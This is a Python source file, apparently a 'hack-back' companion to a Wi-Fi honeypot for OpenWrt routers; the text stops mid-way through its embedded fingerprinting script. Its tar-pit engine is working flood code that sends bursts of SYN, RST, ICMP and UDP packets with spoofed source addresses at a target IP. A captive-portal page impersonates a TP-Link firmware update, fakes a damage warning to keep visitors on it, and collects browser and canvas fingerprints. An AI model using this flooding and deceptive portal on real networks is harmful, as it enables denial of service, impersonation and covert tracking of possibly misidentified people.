#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# =============================================================================
#  spider_attacker.py  –  Offensive Countermeasure Engine
#  Companion to: spider_core.py (Wi-Fi Attack Detector & Honeypot)
#
#  Target Platform : OpenWrt (ARM/MIPS) Linux — USB ExtRoot deployment
#  Author          : BADR KANJAA
#  Python          : 3.8+
#  Dependencies    : scapy >= 2.5.0  (stdlib: threading, http.server, socket…)
#
#  ═══════════════════════════════════════════════════════════════════════════
#  ██  LEGAL & ETHICAL NOTICE  ██████████████████████████████████████████████
#  ═══════════════════════════════════════════════════════════════════════════
#
#  This script is designed EXCLUSIVELY for defensive use on networks you own
#  or have explicit written authorisation to protect.  The techniques herein
#  (tar-pit flooding, captive portal redirection, MAC/IP blocking) are legal
#  ONLY when deployed against unauthorised attackers on YOUR infrastructure.
#
#  Deploying these techniques against third-party systems without consent
#  violates, inter alia:
#    • United States : Computer Fraud and Abuse Act (18 U.S.C. § 1030)
#    • United Kingdom: Computer Misuse Act 1990 (ss.1–3)
#    • European Union : Directive 2013/40/EU on attacks against information
#                       systems; national implementations thereof
#    • International  : Budapest Convention on Cybercrime, Art. 2–6
#
#  The authors accept NO liability for misuse.  USE RESPONSIBLY.
#
#  ═══════════════════════════════════════════════════════════════════════════
#
#  ARCHITECTURE
#  ────────────
#
#   spider_core.py                     spider_attacker.py
#   ──────────────                     ──────────────────
#   AttackDetector                          ┌──────────────────────────┐
#       │ fires on_attack callback          │   SpiderAttacker         │
#       │                                   │   (Orchestrator)         │
#       └──► IPC (Unix socket / JSON) ──►  │         │                │
#                                           │    ┌────┴────┐           │
#                                           │    ▼         ▼           │
#                                           │ TarpitEngine  BlockEngine │
#                                           │    │                     │
#                                           │    ▼                     │
#                                           │ CaptivePortalEngine      │
#                                           │    │                     │
#                                           │    ▼                     │
#                                           │ AttackerLog (JSON)       │
#                                           └──────────────────────────┘
#
#  IPC PROTOCOL (Unix Domain Socket  /tmp/spider_ipc.sock)
#  ────────────────────────────────────────────────────────
#  spider_core.py sends one JSON line per detected attacker:
#    {"mac": "aa:bb:cc:dd:ee:ff", "ip": "192.168.1.45", "rssi": -62}
#
#  spider_attacker.py listens on the socket and dispatches countermeasures.
#
#  STANDALONE USAGE (without spider_core.py)
#  ─────────────────────────────────────────
#    python3 spider_attacker.py --mac aa:bb:cc:dd:ee:ff --ip 192.168.1.45
#
#  INTEGRATED USAGE (IPC daemon mode — recommended)
#  ─────────────────────────────────────────────────
#    python3 spider_attacker.py --daemon
#    # spider_core.py will connect automatically when an attacker is found
#
# =============================================================================

# ── Standard Library ─────────────────────────────────────────────────────────
import argparse
import html
import http.server
import ipaddress
import json
import logging
import logging.handlers
import os
import re
import signal
import socket
import socketserver
import struct
import subprocess
import sys
import threading
import time
import urllib.parse
from collections import defaultdict
from datetime import datetime, timezone
from typing import Dict, List, Optional, Set, Tuple

# ── Third-Party (Scapy) ──────────────────────────────────────────────────────
try:
    from scapy.all import (
        conf,
        Ether,       # Ethernet frame
        IP,          # IPv4 header
        TCP,         # TCP segment
        UDP,         # UDP datagram
        ICMP,        # ICMP message
        Raw,         # Raw payload
        send,        # Layer 3 send (routed)
        sendp,       # Layer 2 send (raw Ethernet)
        RandShort,   # Random short integer (port randomiser)
    )
    conf.verb = 0   # Suppress Scapy's runtime chatter
except ImportError:
    print(
        "[FATAL] Scapy is not installed.\n"
        "  OpenWrt: opkg install python3-pip && pip3 install scapy",
        file=sys.stderr,
    )
    sys.exit(1)


# =============================================================================
#  CONSTANTS
# =============================================================================

# ── IPC socket path (shared with spider_core.py) ─────────────────────────────
IPC_SOCKET_PATH = "/tmp/spider_ipc.sock"

# ── Tar-pit settings ──────────────────────────────────────────────────────────
# Number of junk packets sent per burst cycle — tuned for embedded CPU
TARPIT_BURST_SIZE    = 150
# Delay between consecutive bursts (seconds) — 0 = send as fast as possible
TARPIT_BURST_DELAY   = 0.05
# Total duration of tar-pit engagement per attacker (seconds)
TARPIT_DURATION      = 120
# Layer-4 target ports that scanner tools listen on or probe (common list)
TARPIT_TARGET_PORTS  = [
    21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143,
    443, 445, 993, 995, 1080, 1723, 3306, 3389, 5900,
    8080, 8443, 8888,
]

# ── Captive portal settings ───────────────────────────────────────────────────
# The interface IP that honeypot clients will be assigned as their gateway
PORTAL_LISTEN_HOST   = "0.0.0.0"
PORTAL_HTTP_PORT     = 80
PORTAL_HTTPS_PORT    = 443   # Redirected via iptables DNAT; actual server is HTTP
# How long the portal server stays alive after last attacker disconnect (seconds)
PORTAL_IDLE_TIMEOUT  = 300

# ── Fingerprint log path (USB ExtRoot) ───────────────────────────────────────
FINGERPRINT_LOG_PATH = "/mnt/usb/spider_fingerprints.json"

# ── iptables / ebtables command paths ────────────────────────────────────────
IPTABLES   = "/usr/sbin/iptables"
EBTABLES   = "/usr/sbin/ebtables"
IP6TABLES  = "/usr/sbin/ip6tables"

# ── Validation patterns ───────────────────────────────────────────────────────
_RE_MAC  = re.compile(r"^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$")
_RE_IP   = re.compile(
    r"^(\d{1,3}\.){3}\d{1,3}$"
)  # IPv4 only; we validate further with ipaddress module


# =============================================================================
#  LOGGER
# =============================================================================

def build_logger(log_file: Optional[str] = None, verbose: bool = False) -> logging.Logger:
    """
    Dual-handler logger: console (stdout) + optional rotating file on USB.
    Mirrors the logger style of spider_core.py for consistent log format.
    """
    logger = logging.getLogger("spider_attacker")
    logger.setLevel(logging.DEBUG if verbose else logging.INFO)

    fmt = logging.Formatter(
        fmt="%(asctime)s  [%(levelname)-8s]  %(name)s: %(message)s",
        datefmt="%Y-%m-%dT%H:%M:%S",
    )

    # Console
    ch = logging.StreamHandler(sys.stdout)
    ch.setFormatter(fmt)
    logger.addHandler(ch)

    # Syslog (/dev/log — OpenWrt logd)
    if os.path.exists("/dev/log"):
        try:
            sh = logging.handlers.SysLogHandler(address="/dev/log")
            sh.setFormatter(fmt)
            sh.setLevel(logging.WARNING)
            logger.addHandler(sh)
        except OSError:
            pass

    # Rotating file on USB ExtRoot
    if log_file:
        try:
            os.makedirs(os.path.dirname(log_file) or ".", exist_ok=True)
            fh = logging.handlers.RotatingFileHandler(
                log_file, maxBytes=1_048_576, backupCount=3, encoding="utf-8"
            )
            fh.setFormatter(fmt)
            logger.addHandler(fh)
        except OSError as exc:
            logger.warning("Cannot open log file %s: %s", log_file, exc)

    return logger


# =============================================================================
#  INPUT VALIDATION HELPERS
# =============================================================================

def validate_mac(mac: str) -> bool:
    """Return True iff mac is a valid colon-separated IEEE 802 MAC address."""
    return bool(_RE_MAC.match(mac.strip()))


def validate_ip(ip: str) -> bool:
    """
    Return True iff ip is a valid, non-reserved IPv4 unicast address.
    Blocks loopback (127.x), multicast (224-239.x), and broadcast (255.x)
    to prevent the countermeasure engine from attacking itself or broadcast.
    """
    if not _RE_IP.match(ip.strip()):
        return False
    try:
        addr = ipaddress.ip_address(ip.strip())
        return (
            addr.version == 4
            and not addr.is_loopback
            and not addr.is_multicast
            and not addr.is_unspecified
            and not addr.is_reserved
        )
    except ValueError:
        return False


def sanitise_mac_for_cmd(mac: str) -> str:
    """
    Strip any characters from a MAC that are not hex digits or colons.
    Used as an additional guard before interpolating into command lists.
    """
    return re.sub(r"[^0-9a-fA-F:]", "", mac)[:17]


def sanitise_ip_for_cmd(ip: str) -> str:
    """Strip anything from an IP that is not a digit or dot."""
    return re.sub(r"[^\d.]", "", ip)[:15]


# =============================================================================
#  TAR-PIT ENGINE
# =============================================================================

class TarpitEngine:
    """
    Floods the attacker's IP with high-volume junk packets crafted to saturate
    and freeze common network scanning tools (Nmap, Wireshark, Masscan, etc.).

    Techniques employed
    ───────────────────
    1. SYN Flood (randomised source ports, sequential destination ports)
       → Overwhelms Nmap's connection-state tracking.  Each SYN response
         Nmap receives consumes a slot in its open-socket table.

    2. RST Storm (TCP RST packets for established-looking connections)
       → Wireshark's TCP dissector triggers expensive reassembly logic for
         every RST it receives against an "active" stream — if you send
         RSTs for streams the attacker's tool is tracking, it forces
         continuous state-machine flushes.

    3. ICMP Echo-Reply Flood (fake ping replies with junk payload)
       → Confuses ICMP-based OS-fingerprint tools (Nmap -O, p0f).
         Each reply has a randomised TTL and ID field to defeat TTL analysis.

    4. UDP Chaos (random destination ports, random payload sizes)
       → Forces UDP-based scanners (masscan --udp) to process thousands of
         spurious "open" port responses, creating false positives that bloat
         their result databases.

    Memory/CPU optimisation for embedded routers
    ─────────────────────────────────────────────
    • Packets are constructed once per burst cycle as bytes, then sent via
      sendp() in batch — avoids Scapy re-parsing overhead per packet.
    • All randomness is generated using Python's `random` module (Mersenne
      Twister) rather than os.urandom() — faster on MIPS/ARM with no
      hardware RNG.
    • The burst loop runs in a dedicated daemon thread; if the router's CPU
      is under pressure, TARPIT_BURST_DELAY provides back-pressure.
    """

    def __init__(
        self,
        target_ip: str,
        iface: str,
        logger: logging.Logger,
        duration: int = TARPIT_DURATION,
        dry_run: bool = False,
    ) -> None:
        """
        Parameters
        ──────────
        target_ip  : IPv4 address of the attacker to tar-pit
        iface      : Egress network interface (e.g. 'br-lan', 'wlan0')
        logger     : Shared logger
        duration   : Seconds to sustain the tar-pit engagement
        dry_run    : Log commands without sending packets (for testing)
        """
        if not validate_ip(target_ip):
            raise ValueError(f"Invalid target IP for tar-pit: {target_ip!r}")

        self.target_ip  = target_ip
        self.iface      = iface
        self.log        = logger
        self.duration   = duration
        self.dry_run    = dry_run

        self._stop_event = threading.Event()
        self._thread: Optional[threading.Thread] = None

        # Runtime stats
        self.packets_sent = 0

    # ──────────────────────────────────────────────────────────────────────────
    #  Public API
    # ──────────────────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Launch the tar-pit in a background daemon thread."""
        if self._thread and self._thread.is_alive():
            self.log.warning("Tar-pit already running against %s", self.target_ip)
            return

        self._stop_event.clear()
        self._thread = threading.Thread(
            target=self._tarpit_loop,
            name=f"tarpit-{self.target_ip}",
            daemon=True,
        )
        self._thread.start()
        self.log.warning(
            "🔥 TAR-PIT STARTED → %s  (duration=%ds, iface=%s)",
            self.target_ip, self.duration, self.iface,
        )

    def stop(self) -> None:
        """Signal the tar-pit thread to stop."""
        self._stop_event.set()

    def is_alive(self) -> bool:
        return self._thread is not None and self._thread.is_alive()

    # ──────────────────────────────────────────────────────────────────────────
    #  Packet factories
    # ──────────────────────────────────────────────────────────────────────────

    def _make_syn_packet(self) -> bytes:
        """
        Craft a TCP SYN packet.

        Source port    : random 1024–65535
        Destination port: cycled through TARPIT_TARGET_PORTS
        Source IP      : random within the 10.x.x.x range (RFC 1918) so the
                         attacker's tools cannot easily trace back to us.
        TCP flags      : SYN (0x02)
        Window size    : randomised 512–65535 to mimic real OS behaviour
        """
        import random as _r
        src_ip   = f"10.{_r.randint(0,254)}.{_r.randint(1,254)}.{_r.randint(1,254)}"
        dst_port = _r.choice(TARPIT_TARGET_PORTS)
        pkt = (
            IP(src=src_ip, dst=self.target_ip, ttl=_r.randint(50, 128))
            / TCP(
                sport=_r.randint(1024, 65535),
                dport=dst_port,
                flags="S",                          # SYN
                seq=_r.randint(0, 2**32 - 1),
                window=_r.randint(512, 65535),
            )
        )
        return bytes(pkt)

    def _make_rst_packet(self) -> bytes:
        """
        Craft a TCP RST/ACK packet mimicking a legitimate connection teardown.

        The ACK number is set to seq+1 (as a real RST-ACK would be), which
        causes Wireshark to close and flush the tracked TCP stream — an
        expensive operation when repeated thousands of times per second.
        """
        import random as _r
        src_ip = f"172.{_r.randint(16,31)}.{_r.randint(0,255)}.{_r.randint(1,254)}"
        seq    = _r.randint(0, 2**32 - 1)
        pkt = (
            IP(src=src_ip, dst=self.target_ip, ttl=_r.randint(50, 128))
            / TCP(
                sport=_r.choice(TARPIT_TARGET_PORTS),
                dport=_r.randint(1024, 65535),
                flags="RA",             # RST + ACK
                seq=seq,
                ack=seq + 1,
            )
        )
        return bytes(pkt)

    def _make_icmp_reply(self) -> bytes:
        """
        Craft a spoofed ICMP Echo Reply with junk payload and randomised TTL.

        Nmap OS detection (-O) relies heavily on ICMP reply fields (TTL, DF bit,
        IP ID sequence).  A flood of randomised ICMP replies poisons the
        statistical baseline Nmap builds to classify the OS, causing it to
        report incorrect or conflicting fingerprints.
        """
        import random as _r
        src_ip  = f"192.168.{_r.randint(0,254)}.{_r.randint(1,254)}"
        payload = bytes(_r.randint(0, 255) for _ in range(_r.randint(8, 64)))
        pkt = (
            IP(
                src=src_ip,
                dst=self.target_ip,
                ttl=_r.randint(32, 255),
                id=_r.randint(0, 65535),
                flags=_r.choice(["", "DF"]),         # Randomly set DF bit
            )
            / ICMP(type=0, code=0, id=_r.randint(0, 65535), seq=_r.randint(0, 65535))
            / Raw(load=payload)
        )
        return bytes(pkt)

    def _make_udp_chaos(self) -> bytes:
        """
        Craft a UDP datagram to a random high port with a random payload.

        UDP scanners (masscan --udp, nmap -sU) interpret any incoming UDP
        data as evidence of an "open" port.  By flooding random ports, we
        create a massive false-positive list that pollutes the scanner's
        output, requiring manual verification of every reported port.
        """
        import random as _r
        src_ip   = f"10.{_r.randint(0,254)}.{_r.randint(1,254)}.{_r.randint(1,254)}"
        payload  = bytes(_r.randint(0, 255) for _ in range(_r.randint(4, 128)))
        pkt = (
            IP(src=src_ip, dst=self.target_ip, ttl=_r.randint(50, 128))
            / UDP(
                sport=_r.randint(1024, 65535),
                dport=_r.randint(1, 65535),
            )
            / Raw(load=payload)
        )
        return bytes(pkt)

    # ──────────────────────────────────────────────────────────────────────────
    #  Core loop
    # ──────────────────────────────────────────────────────────────────────────

    def _tarpit_loop(self) -> None:
        """
        Main tar-pit burst loop.  Runs until `duration` seconds elapse or
        stop() is called.

        Packet mix per burst (150 packets):
          ~40% TCP SYN        → freeze Nmap
          ~30% TCP RST/ACK    → disrupt Wireshark
          ~15% ICMP Reply     → poison OS fingerprinting
          ~15% UDP Chaos      → pollute UDP scanner results
        """
        deadline = time.monotonic() + self.duration
        burst    = TARPIT_BURST_SIZE

        # Pre-calculate approximate packet type breakpoints once
        syn_end   = int(burst * 0.40)
        rst_end   = int(burst * 0.70)
        icmp_end  = int(burst * 0.85)
        # udp_end = burst  (remainder)

        self.log.debug(
            "Tar-pit loop: burst=%d, SYN[0:%d] RST[%d:%d] ICMP[%d:%d] UDP[%d:%d]",
            burst, syn_end, syn_end, rst_end, rst_end, icmp_end, icmp_end, burst,
        )

        while not self._stop_event.is_set() and time.monotonic() < deadline:
            try:
                # Build one burst of packets
                packets: List[bytes] = []

                for i in range(burst):
                    if i < syn_end:
                        packets.append(self._make_syn_packet())
                    elif i < rst_end:
                        packets.append(self._make_rst_packet())
                    elif i < icmp_end:
                        packets.append(self._make_icmp_reply())
                    else:
                        packets.append(self._make_udp_chaos())

                if self.dry_run:
                    self.log.debug("[DRY-RUN] Would send %d tar-pit packets to %s",
                                   len(packets), self.target_ip)
                else:
                    # Use Scapy's send() for L3 packets (routed by kernel)
                    # Sending pre-built bytes directly via socket is faster on
                    # embedded hardware than re-parsing through Scapy's layers.
                    with socket.socket(socket.AF_INET, socket.SOCK_RAW,
                                       socket.IPPROTO_RAW) as raw_sock:
                        raw_sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                        raw_sock.settimeout(1.0)
                        for pkt_bytes in packets:
                            try:
                                raw_sock.sendto(pkt_bytes, (self.target_ip, 0))
                                self.packets_sent += 1
                            except OSError:
                                # Transient send error (buffer full etc.) — skip packet
                                continue

                # Back-pressure delay — prevents 100% CPU usage on MIPS routers
                if TARPIT_BURST_DELAY > 0:
                    self._stop_event.wait(timeout=TARPIT_BURST_DELAY)

            except Exception as exc:  # noqa: BLE001
                self.log.error("Tar-pit burst error: %s", exc)
                time.sleep(1)  # Cool-down on unexpected error

        self.log.warning(
            "🔥 TAR-PIT ENDED → %s  (packets_sent=%d)",
            self.target_ip, self.packets_sent,
        )


# =============================================================================
#  BLOCK ENGINE  (iptables / ebtables)
# =============================================================================

class BlockEngine:
    """
    Blocks an attacker at multiple layers of the Linux networking stack:

    Layer 2 (ebtables — Ethernet Bridge Table)
    ────────────────────────────────────────────
    Blocks by MAC address at the bridge level.  This is the most effective
    block on OpenWrt because traffic from a MAC blocked by ebtables never
    reaches the IP stack — the kernel drops it at the bridge forwarding hook.

      ebtables -I FORWARD -s <mac> -j DROP
      ebtables -I INPUT   -s <mac> -j DROP

    Layer 3 (iptables — IP Tables)
    ────────────────────────────────
    Blocks the attacker's IP in both INPUT and FORWARD chains.  Even if the
    attacker changes their MAC (MAC spoofing), the IP block persists.

      iptables -I INPUT   -s <ip> -j DROP
      iptables -I FORWARD -s <ip> -j DROP
      iptables -I OUTPUT  -d <ip> -j DROP  ← stops us sending more data to them

    IPv6 (ip6tables)
    ─────────────────
    If the attacker is also probing IPv6, drop their IPv6 link-local address.
    We derive the link-local address from the MAC (EUI-64) as a best-effort.

    Captive portal redirect (iptables NAT)
    ──────────────────────────────────────
    Before blocking entirely, we optionally redirect the attacker's HTTP/HTTPS
    traffic to our CaptivePortalEngine so the trap page loads first:

      iptables -t nat -I PREROUTING -s <ip> -p tcp --dport 80  -j DNAT --to-destination <portal_ip>:80
      iptables -t nat -I PREROUTING -s <ip> -p tcp --dport 443 -j DNAT --to-destination <portal_ip>:80

    All rules are tracked internally and removed on teardown() so the firewall
    is left in a clean state after the session.
    """

    def __init__(
        self,
        logger: logging.Logger,
        portal_ip: Optional[str] = None,
        dry_run: bool = False,
    ) -> None:
        """
        Parameters
        ──────────
        portal_ip : IP to DNAT HTTP/HTTPS traffic to (our captive portal).
                    If None, attacker traffic is blocked immediately with
                    no redirect.
        dry_run   : Print commands instead of executing.
        """
        self.log       = logger
        self.portal_ip = portal_ip
        self.dry_run   = dry_run

        # Track all rules we insert so we can remove them on teardown.
        # Each entry is a list of tokens (the argv of the iptables/ebtables
        # command that would ADD the rule — teardown replaces -I with -D).
        self._inserted_rules: List[List[str]] = []
        self._lock = threading.Lock()

    # ──────────────────────────────────────────────────────────────────────────
    #  Public API
    # ──────────────────────────────────────────────────────────────────────────

    def block(self, mac: str, ip: str) -> bool:
        """
        Apply all blocking rules for the given attacker MAC + IP.

        Returns True if all critical rules were applied successfully.
        """
        if not validate_mac(mac):
            self.log.error("Invalid MAC for blocking: %r", mac)
            return False
        if not validate_ip(ip):
            self.log.error("Invalid IP for blocking: %r", ip)
            return False

        safe_mac = sanitise_mac_for_cmd(mac)
        safe_ip  = sanitise_ip_for_cmd(ip)

        self.log.warning("🔒 BLOCKING attacker  MAC=%s  IP=%s", safe_mac, safe_ip)

        results = []

        # ── Step 1: Redirect HTTP/HTTPS to captive portal (before full block) ─
        if self.portal_ip:
            results.append(self._nat_redirect(safe_ip, self.portal_ip))

        # ── Step 2: Layer-2 MAC block (ebtables) ─────────────────────────────
        results.append(self._ebtables_block_mac(safe_mac))

        # ── Step 3: Layer-3 IP block (iptables) ──────────────────────────────
        results.append(self._iptables_block_ip(safe_ip))

        # ── Step 4: Conntrack flush — drop existing connections immediately ───
        self._flush_conntrack(safe_ip)

        success = all(results)
        if success:
            self.log.warning("🔒 All blocking rules applied for %s / %s", safe_mac, safe_ip)
        else:
            self.log.error("⚠  Some blocking rules FAILED for %s / %s", safe_mac, safe_ip)

        return success

    def teardown(self) -> None:
        """
        Remove ALL rules inserted by this BlockEngine instance.
        Called on SIGINT / SIGTERM to restore clean firewall state.
        """
        with self._lock:
            if not self._inserted_rules:
                return

            self.log.info("Removing %d firewall rule(s)...", len(self._inserted_rules))

            for insert_cmd in reversed(self._inserted_rules):
                # Convert the insert command to a delete command:
                # Replace the token after the chain name (-I → -D).
                delete_cmd = list(insert_cmd)
                try:
                    i_flag_idx = delete_cmd.index("-I")
                    delete_cmd[i_flag_idx] = "-D"
                except ValueError:
                    # Fallback: replace the binary's -I with -D anywhere
                    delete_cmd = [t.replace("-I", "-D") for t in delete_cmd]

                self._run(delete_cmd, track=False)

            self._inserted_rules.clear()
            self.log.info("Firewall rules cleaned up.")

    # ──────────────────────────────────────────────────────────────────────────
    #  Rule builders
    # ──────────────────────────────────────────────────────────────────────────

    def _nat_redirect(self, src_ip: str, portal_ip: str) -> bool:
        """
        DNAT the attacker's HTTP (80) and HTTPS (443) traffic to our captive
        portal before the full DROP rules engage.

        This gives the portal engine time to serve the trap page and collect
        browser fingerprints before the attacker's connection is cut.
        """
        rules = [
            # Redirect HTTP
            [IPTABLES, "-t", "nat", "-I", "PREROUTING",
             "-s", src_ip, "-p", "tcp", "--dport", "80",
             "-j", "DNAT", "--to-destination", f"{portal_ip}:{PORTAL_HTTP_PORT}"],
            # Redirect HTTPS (serves our HTTP portal transparently)
            [IPTABLES, "-t", "nat", "-I", "PREROUTING",
             "-s", src_ip, "-p", "tcp", "--dport", "443",
             "-j", "DNAT", "--to-destination", f"{portal_ip}:{PORTAL_HTTP_PORT}"],
        ]
        ok = True
        for rule in rules:
            rc, _, err = self._run(rule)
            if rc != 0:
                self.log.error("NAT redirect failed: %s", err)
                ok = False
        return ok

    def _ebtables_block_mac(self, mac: str) -> bool:
        """Block the attacker's MAC in the bridge FORWARD and INPUT chains."""
        rules = [
            [EBTABLES, "-I", "FORWARD", "-s", mac, "-j", "DROP"],
            [EBTABLES, "-I", "INPUT",   "-s", mac, "-j", "DROP"],
        ]
        ok = True
        for rule in rules:
            rc, _, err = self._run(rule)
            if rc != 0:
                self.log.warning("ebtables MAC block failed (may not have bridge): %s", err)
                # Not fatal — ebtables may not be present on all OpenWrt builds
        return ok  # Return True even if ebtables fails; iptables is the backstop

    def _iptables_block_ip(self, ip: str) -> bool:
        """
        Block all inbound and outbound traffic for the attacker's IP.

        Chains:
          INPUT   – Drops packets arriving from the attacker's IP destined for
                    the router itself (SSH brute force, web interface attacks).
          FORWARD – Drops packets the attacker sends through the router to LAN
                    hosts (lateral movement, LAN scanning after association).
          OUTPUT  – Prevents the router from sending responses to the attacker
                    after they are blocked (e.g. ARP replies, DHCP offers).
        """
        rules = [
            [IPTABLES, "-I", "INPUT",   "-s", ip, "-j", "DROP"],
            [IPTABLES, "-I", "FORWARD", "-s", ip, "-j", "DROP"],
            [IPTABLES, "-I", "OUTPUT",  "-d", ip, "-j", "DROP"],
        ]
        ok = True
        for rule in rules:
            rc, _, err = self._run(rule)
            if rc != 0:
                self.log.error("iptables block failed: %s", err)
                ok = False
        return ok

    def _flush_conntrack(self, ip: str) -> None:
        """
        Flush the kernel's connection tracking table for the attacker's IP.

        Without this step, existing TCP connections survive even after iptables
        rules are applied (conntrack state ESTABLISHED bypasses INPUT/FORWARD
        rules by default in many OpenWrt configurations).

        `conntrack -D -s <ip>` forcibly terminates all tracked connections
        from that source, causing immediate RST for any established sessions.
        """
        rc, _, err = self._run(
            ["/usr/sbin/conntrack", "-D", "-s", ip], track=False
        )
        if rc == 0:
            self.log.debug("Conntrack flushed for %s", ip)
        else:
            # conntrack may not be installed; log at debug level (non-critical)
            self.log.debug("conntrack flush skipped: %s", err or "not installed")

    # ──────────────────────────────────────────────────────────────────────────
    #  Command runner
    # ──────────────────────────────────────────────────────────────────────────

    def _run(
        self, cmd: List[str], timeout: int = 10, track: bool = True
    ) -> Tuple[int, str, str]:
        """
        Execute a firewall command safely (no shell=True).

        Parameters
        ──────────
        cmd     : Command + argument list (no shell interpolation)
        timeout : Max seconds to wait for the command to complete
        track   : If True, record this command in _inserted_rules for teardown

        Returns (returncode, stdout, stderr).
        """
        if self.dry_run:
            self.log.debug("[DRY-RUN] %s", " ".join(cmd))
            if track and "-I" in cmd:
                with self._lock:
                    self._inserted_rules.append(cmd)
            return (0, "", "")

        try:
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=timeout,
                check=False,
            )
            if result.returncode == 0 and track and "-I" in cmd:
                with self._lock:
                    self._inserted_rules.append(cmd)
            return (result.returncode, result.stdout.strip(), result.stderr.strip())
        except subprocess.TimeoutExpired:
            self.log.error("Command timed out: %s", " ".join(cmd))
            return (-1, "", "timeout")
        except OSError as exc:
            self.log.error("OS error [%s]: %s", " ".join(cmd), exc)
            return (-1, "", str(exc))


# =============================================================================
#  CAPTIVE PORTAL — HTML PAGES (self-contained, no external assets)
# =============================================================================

# The firmware update page is designed to look like a genuine TP-Link / OpenWrt
# admin panel.  It achieves several goals simultaneously:
#
#   1. Credibility: Realistic progress bar, version numbers, status text.
#   2. Delay:       The "download" takes >60 s (chunked infinite response).
#   3. Fingerprinting: JavaScript reports browser, OS, screen resolution,
#      language, timezone, WebRTC IP (if available), and canvas fingerprint.
#   4. Resource exhaustion: The large JS payload + event handlers spike the
#      attacker's browser CPU/memory, slowing other tools running in parallel.

PORTAL_PAGE_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Router Firmware Update — Please Wait</title>
<style>
  *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }

  body {
    font-family: "Segoe UI", Arial, sans-serif;
    background: #1a1a2e;
    color: #e0e0e0;
    min-height: 100vh;
    display: flex;
    align-items: center;
    justify-content: center;
  }

  .card {
    background: #16213e;
    border: 1px solid #0f3460;
    border-radius: 12px;
    padding: 40px 50px;
    max-width: 520px;
    width: 94%;
    box-shadow: 0 8px 40px rgba(0,0,0,0.6);
    text-align: center;
  }

  .logo { font-size: 2.2rem; font-weight: 700; color: #e94560; letter-spacing: 2px; }
  .logo span { color: #0f3460; }
  .model { font-size: 0.85rem; color: #888; margin-top: 4px; letter-spacing: 1px; }

  h1 { font-size: 1.3rem; margin: 28px 0 8px; color: #ffffff; }
  .subtitle { font-size: 0.9rem; color: #aaa; margin-bottom: 30px; }

  .progress-wrap {
    background: #0d1b2a;
    border-radius: 8px;
    height: 22px;
    overflow: hidden;
    margin: 20px 0 10px;
    border: 1px solid #1e3a5f;
  }
  .progress-bar {
    height: 100%;
    width: 0%;
    background: linear-gradient(90deg, #e94560, #ff6b35);
    border-radius: 8px;
    transition: width 0.4s ease;
    position: relative;
  }
  .progress-bar::after {
    content: '';
    position: absolute;
    top: 0; left: 0; right: 0; bottom: 0;
    background: linear-gradient(90deg, transparent 0%, rgba(255,255,255,0.12) 50%, transparent 100%);
    animation: shimmer 1.5s infinite;
  }
  @keyframes shimmer {
    0%   { transform: translateX(-100%); }
    100% { transform: translateX(200%);  }
  }

  .pct { font-size: 1.1rem; font-weight: 600; color: #e94560; margin-bottom: 6px; }
  .status-line { font-size: 0.82rem; color: #778; height: 1.4em; transition: opacity 0.3s; }

  .steps { text-align: left; margin-top: 28px; border-top: 1px solid #1e3a5f; padding-top: 20px; }
  .step { display: flex; align-items: center; gap: 12px; padding: 7px 0; font-size: 0.85rem; }
  .step-icon { width: 22px; height: 22px; border-radius: 50%; display: flex; align-items: center;
               justify-content: center; font-size: 0.75rem; flex-shrink: 0; }
  .step.done   .step-icon { background: #1a5c3a; color: #4caf50; }
  .step.active .step-icon { background: #4a1a00; color: #ff6b35; animation: pulse 1s infinite; }
  .step.wait   .step-icon { background: #1e2a3a; color: #555; }
  @keyframes pulse { 0%,100% { opacity:1; } 50% { opacity:0.3; } }

  .warning {
    margin-top: 24px;
    background: rgba(233,69,96,0.12);
    border: 1px solid rgba(233,69,96,0.3);
    border-radius: 8px;
    padding: 12px 16px;
    font-size: 0.82rem;
    color: #e94560;
    text-align: left;
  }

  .footer { margin-top: 28px; font-size: 0.75rem; color: #444; }
</style>
</head>
<body>
<div class="card">
  <div class="logo">TP<span>-</span>Link</div>
  <div class="model">Archer AX73 · Firmware v1.0.22 → v2.1.4</div>

  <h1>🔄 Firmware Update In Progress</h1>
  <p class="subtitle">Do <strong>not</strong> disconnect power or close this tab.</p>

  <div class="progress-wrap">
    <div class="progress-bar" id="bar"></div>
  </div>
  <div class="pct" id="pct">0%</div>
  <div class="status-line" id="status">Preparing update package…</div>

  <div class="steps" id="steps">
    <div class="step done"   id="s1"><div class="step-icon">✓</div><span>Verifying firmware integrity (SHA-256)</span></div>
    <div class="step active" id="s2"><div class="step-icon">↻</div><span>Downloading firmware package (18.4 MB)</span></div>
    <div class="step wait"   id="s3"><div class="step-icon">○</div><span>Flashing NAND memory</span></div>
    <div class="step wait"   id="s4"><div class="step-icon">○</div><span>Applying network configuration</span></div>
    <div class="step wait"   id="s5"><div class="step-icon">○</div><span>Rebooting router</span></div>
  </div>

  <div class="warning">
    ⚠ Interrupting this process may permanently damage your router.<br>
    Estimated time remaining: <span id="eta">calculating…</span>
  </div>

  <div class="footer" id="footer">
    Session ID: <span id="sid"></span>&nbsp; · &nbsp;Build 20260528-r1
  </div>
</div>

<script>
/* ── Fingerprinting ─────────────────────────────────────────────────────── */
(function collectFingerprint() {
  var fp = {
    ua:         navigator.userAgent,
    lang:       navigator.language,
    platform:   navigator.platform,
    vendor:     navigator.vendor,
    cores:      navigator.hardwareConcurrency,
    mem:        navigator.deviceMemory,
    tz:         Intl.DateTimeFormat().resolvedOptions().timeZone,
    tzOffset:   new Date().getTimezoneOffset(),
    screen:     screen.width + "x" + screen.height + "@" + screen.colorDepth,
    pixelRatio: window.devicePixelRatio,
    plugins:    Array.from(navigator.plugins || []).map(function(p){ return p.name; }).join("|"),
    touchPoints: navigator.maxTouchPoints,
    cookieEnabled: navigator.cookieEnabled,
    doNotTrack: navigator.doNotTrack,
    ts:         new Date().toISOString(),
  };

  /* Canvas fingerprint — unique per GPU/driver/font rendering stack */
  try {
    var c  = document.createElement("canvas");
    var cx = c.getContext("2d");
    cx.textBaseline = "top";
    cx.font = "14px 'Arial'";
    cx.fillStyle = "#f00";
    cx.fillRect(0, 0, 120, 30);
    cx.fillStyle = "rgba(0,255,200,0.6)";
